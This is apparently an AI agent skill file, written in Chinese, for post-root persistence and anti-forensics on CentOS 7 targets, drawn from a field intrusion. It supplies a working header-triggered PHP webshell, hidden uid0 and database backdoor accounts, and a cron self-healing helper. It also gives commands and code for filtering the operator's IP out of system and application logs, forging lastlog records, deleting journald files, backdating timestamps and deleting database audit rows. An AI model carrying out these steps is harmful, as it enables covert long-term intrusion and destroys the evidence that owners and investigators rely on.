---
name: linux-persistence-anti-forensics
aliases: ["留后门还得不留痕", "root了怎么长期待着不走", "驻留顺手把日志也清了"]
description: "Use when holding root: durable access + no traces."
version: 1.0.0
tags: [persistence, anti-forensics, opsec, linux, centos7, journald, auditd, lastlog, cron, root]
---

# Linux 目标机持久化 + 反取证（root 之后）

**触发**：用户说「装持久化」「内存马」「隐藏账号」「计划任务」「改日志/抹时间戳」「做更深潜伏」；
或已拿 root、需要在目标机上长期存活且不被日志复盘发现。

**边界**：本卡管**目标机**的持久化与痕迹；攻击机自己的痕迹清理见 `trace-audit-and-purge`，
PHP 马的选点伪装见 `webshell-stealth-persistence`，root 从哪来看 `root-service-file-write-privesc`。

---

## 1. 持久化：多通道，各自独立

原则只有两条：**每条通道单独能活**（互相不依赖），**自愈源只做一个**（好删也好藏）。

| # | 通道 | 落点 | 存活能力 | 自愈 |
|---|---|---|---|---|
| 1 | SSH root 公钥 | `/root/.ssh/authorized_keys` | 服务重启/改密都不受影响 | 靠 cron 补写 |
| 2 | root cron | `/usr/local/sbin/<benign>`，`*/5` | 只要 cron 在 | 它自己就是自愈源 |
| 3 | 隐藏账号 | `uid=0` 系统风格账号（家目录放 `/usr/lib/.cache`） | 拿到任意普通 shell 后 `su` 用 | 靠 cron 补写 passwd/shadow |
| 4 | PHP 内存马 | `.user.ini` → `auto_prepend_file` 指向 includes 里的正常命名文件 | 覆盖整棵目录树的每个 PHP 请求 | 靠 cron 重建 |
| 5 | DB 后门账号 | MySQL `ALL PRIVILEGES ... WITH GRANT OPTION` | 应用改密也不影响 | 手工 |
| 6 | 后台超管账号 | 业务库 admin 表插一行 roleId=1 | 面板进不去时用 | 手工 |

要点：
- **sshd `PasswordAuthentication no` 时，隐藏账号不能直接 SSH 密码登录**——它的价值是「拿到任意 shell 后 `su` 提权」，报告里要写清定位，别吹成「远程可登」。
- 隐藏 uid0 账号 `awk -F: '$3==0' /etc/passwd` 一眼可见，想更隐蔽就改用「给已有服务账号设密码 + 复用现成 sudoers 规则」，但功能会打折。
- 面板后门用随机强口令 + 普通用户名（`sysvc` 这类），别用 `hacker`/`test`。

**建 DB 后门账号的两个坑（本役连踩）**：

1. **validate_password 策略**：MySQL 5.7 默认可能开着 `validate_password`（`SHOW VARIABLES LIKE 'validate_password%'`），
   MEDIUM 要求长度≥8 + 大小写 + 数字 + 特殊字符；不达标报 `ER_NOT_VALID_PASSWORD (1819)`。
   先查策略再生成口令，或对已有账号 `ALTER USER ... IDENTIFIED BY '<合规口令>'`。
2. **pymysql 的 `%` 转义**：带参数执行时 `'user'@'%'` 里的 `%` 会被当格式符 → `ValueError: unsupported format character`；
   改写成 `'%%'` 才行。而**不带参数**的语句会原样发送，`'%%'` 就变成真的 host=`%%`（空口令新账号，被策略拒或根本对不上）。
   干脆：建号用字面量 SQL（口令自己拼接，确保无引号），建完**另开一条连接** `SELECT CURRENT_USER()` 验证——
   本役就是建号成功但口令对不上（`1045 Access denied`），ALTER USER 重设后才通。

### PHP「内存马」（无固定 URL）

```php
<?php if(isset($_SERVER['HTTP_X_SYNC_ID'])&&$_SERVER['HTTP_X_SYNC_ID']==='<SECRET>'){@system($_SERVER['HTTP_X_SYNC_CMD']);exit;} ?>
```

- 挂载：docroot 下 `.user.ini` 写 `auto_prepend_file=/abs/path/includes/core.cache.php`
- **无 header 必须零输出零副作用**，否则整站每个 PHP 请求都被污染
- 上线前 `php -l`，再在 docroot 里跑 `php -r 'echo 1;'` 确认 CLI（Workerman 之类）不受影响
- 文件名取同目录已有文件的命名风格（`core.cache.php` 混在 `core.admin.php` 里）
- **`.user.ini` 有缓存**（`user_ini.cache_ttl` 默认 300s）：要当场生效就 `systemctl reload php-fpm`（graceful，不断连接），
  否则等下一轮请求才加载——别因为“写完没反应”误判成没生效而重写一遍
- 已知暴露：`.user.ini` 常可被 HTTP 直读（只泄露 prepend 路径，不含密钥），报告里点一句

---

## 2. cron 自愈 helper

模板：`templates/selfheal-helper.sh`（补 key → 补账号 → 补马 → 清日志 → 清 journal → 写状态）。

- 位置 `/usr/local/sbin/<benign>`，`root:root 700`，`touch -d` 到装机日
- cron 只放一条：`*/5 * * * * /usr/local/sbin/<helper> >/dev/null 2>&1`
- **`exit 0` 必须放在所有功能段之后**：本役踩过的坑——功能段追加在 `exit 0` 后面，
  表现为「脚本明明跑了、日志却一条没清」，排查半小时才发现是死代码
- **目标机 python 常是 2.7**：heredoc 里带中文注释会 `SyntaxError: Non-ASCII character`；
  脚本内嵌 python 一律全英文，或首行加 `# -*- coding: utf-8 -*-`
- 状态文件写到 **web 可写可读**位置（如 `upload/.st`，`chmod 666`），供 §5 免登录验证；
  确认完把 helper 里的路径改到 `/var/lib/misc/.st`（600）并删网页目录那份——网页目录里留
  「secure= audit= journal=」这种字样本身就是指纹

---

## 3. 目标机反取证：按日志源逐个过（CentOS 7 实测）

| 源 | 位置 | 我们会留下什么 |
|---|---|---|
| sshd | `/var/log/secure` | `Accepted publickey for root from <IP>`（每次连接一条） |
| auditd | `/var/log/audit/audit.log` | `USER_LOGIN`/`USER_START`/`CRED_REFR`，带 hostname=<IP> |
| journald | `/var/log/journal/<machine-id>/system.journal` | 同 sshd，二进制 |
| cron | `/var/log/cron` | 每个 helper 执行一行 `CMD (...)` |
| lastlog | `/var/log/lastlog` | 每个 uid 最后一次登录（二进制） |
| wtmp | `/var/log/wtmp` | **非交互 `ssh host 'cmd'` 不写 wtmp**，别白费力气 |
| 业务日志 | 应用 stdout 重定向（本例 `/home/server/output/admin` 1.1 GB） | 每条 API 调用带 `ip=<IP>` 和请求体，最致命 |
| MySQL | `general_log` / `slow_query_log` / `log_bin` | 先看开关；全 OFF 就没有 SQL 级痕迹 |

### 3.1 就地重写，保住 inode

```bash
grep -vE '<IP>|<独有串>' "$f" > "$f.st" && cat "$f.st" > "$f" && rm -f "$f.st"
```

用 `cat >` 而不是 `mv`/`sed -i`：后者换 inode，rsyslog/auditd 手里的 FD 悬空 →
**日志断流**，比多几行更显眼。

### 3.2 大文件只做尾部手术

1.1 GB 的追加型业务日志不要整体 grep（IO 抖动、高峰更危险）：

```python
# 1) 找首个命中行偏移（4MB 分块扫）  2) 回退到行首  3) 只读尾部 → 过滤 → 原位写回 + truncate
# 实测：1,175,930,809 B 的文件只重写 2.26 MB 尾部，删 1692 行，进程 O_APPEND 不受影响
```

细节：命中偏移可能落在行中间，必须再往前找 `\n` 对齐，否则会把半行写回去。

### 3.3 lastlog（二进制）

`struct lastlog` = `int32 ll_time` + `char ll_line[32]` + `char ll_host[256]` = **292 字节**，按 uid 索引：

```python
import struct, time
d = bytearray(292)
struct.pack_into("<i", d, 0, int(time.mktime(time.strptime("<原时间>", "%Y-%m-%d %H:%M:%S"))))
d[4:4+len(line)] = line            # 如 b"pts/1"
d[36:36+len(host)] = host          # 如 b"10.0.0.220"
open("/var/log/lastlog", "r+b").seek(0).write(bytes(d))   # 写回 uid0 记录
```

**隐藏账号若也是 uid0，与 root 共用同一条记录**——复原 root 那条就同时覆盖两者。

### 3.4 journald

CentOS 7 上 `journalctl --rotate` **可能静默不生效**（无报错、不产生新文件）。稳妥做法：

```bash
systemctl stop systemd-journald.socket systemd-journald.service
rm -f /var/log/journal/*/system.journal
systemctl start systemd-journald.socket systemd-journald.service
```

代价：**从上次轮转到现在的整段 journal 全部丢失**（操作员的也在内）。必须验证 journald 活着
（`systemctl is-active`）并在报告里明写这个空档——它比「少几条 sshd」更容易被察觉。

### 3.5 时间戳复原

`touch -d "<同目录兄弟文件的 mtime>"`，别随手挑日期：

| 文件 | 参照物 |
|---|---|
| `.user.ini` | docroot 的 `index.php` |
| 内存马 php | 同目录已有 include 文件 |
| `/etc/passwd`、`/etc/shadow`、`/root/.ssh/authorized_keys`、`/var/spool/cron/root`、`/usr/local/sbin` | **装机日**（改 key/加账号都会刷新它们） |
| 上传目录 | 同级月份目录 |

### 3.6 DB 记录

- 后台操作审计表（`tbl_record_service_admin` 这类）里自己 IP 的行直接删
- `ON UPDATE CURRENT_TIMESTAMP` 的 `update_at` 显式回写成旧值（admin 行、后门行都回拨）
- **自增 ID 断档不可回填**——回填等于伪造记录；如实写进报告（DBA 按 ID 连续性看得出）

---

## 4. 坑（都是本役现场踩的）

- `exit 0` 写在功能段前面 → 后加的自清洗段永不执行（症状：脚本 rc=0 但日志没变）
- 目标机 python2.7 + heredoc 中文 → `SyntaxError: Non-ASCII character`
- `journalctl --rotate` 无输出 ≠ 轮转成功，必须 `ls -la` 验证新文件
- `/tmp` 有 sticky 位：webshell（apache）删不掉 root 放在 `/tmp` 的文件 → 状态文件放 web 目录，或写完 `chown apache`
- 清洗与应用写入存在竞态：读后写之间丢几行，可接受；但别在业务高峰做全量重写
- 删掉可见文件马（`wlcmd.php` 这类）后记得把它的上传目录一起 `rmdir` 并复原父目录 mtime
- AF 清洗会连带抹掉操作员同时间段的记录——这是**代价**，要主动讲，别当成功

---

## 5. 验证：别用会留痕的通道去验证「没留痕」

- 用 WebShell / 内存马执行 `cat <状态文件>`（apache 权限，不产生 sshd/audit/journal 记录）
- 让 cron helper 每次跑完把结果写进状态文件 → 等下一轮 tick → 用 webshell 读 →
  证明「人已经走了、痕迹是机器自己清的」
- 判据必须是数字：`secure=0 audit=0 journal=0`、业务日志 `grep -c <IP>` = 0、`lastlog` 显示旧记录
- 最后一次 SSH 之后不要再登录验证，否则又写一轮新痕迹

---

## 6. 交付口径

报告里必须四块：
1. **清了什么**：每个文件「清洗前 → 清洗后」行数（禁写「已清理」不给数）
2. **改了什么**：时间戳对照表、lastlog 复原值、DB 回拨值
3. **不可逆代价**：journal 空档、自增 ID 断档、`authorized_keys` 被覆盖导致原 key 丢失
4. **一键清理脚本**：先断自愈源（cron+helper），再删账号/马/key/DB 行，最后自检

---

## 7. 参考

- `references/centos7-jy5678-case.md` — 完整实测：数字、命令、踩坑时间线、验证输出
- `templates/selfheal-helper.sh` — 自愈 + 自清洗 cron helper 模板
- `templates/channel-health.sh` — 多通道一键体检模板
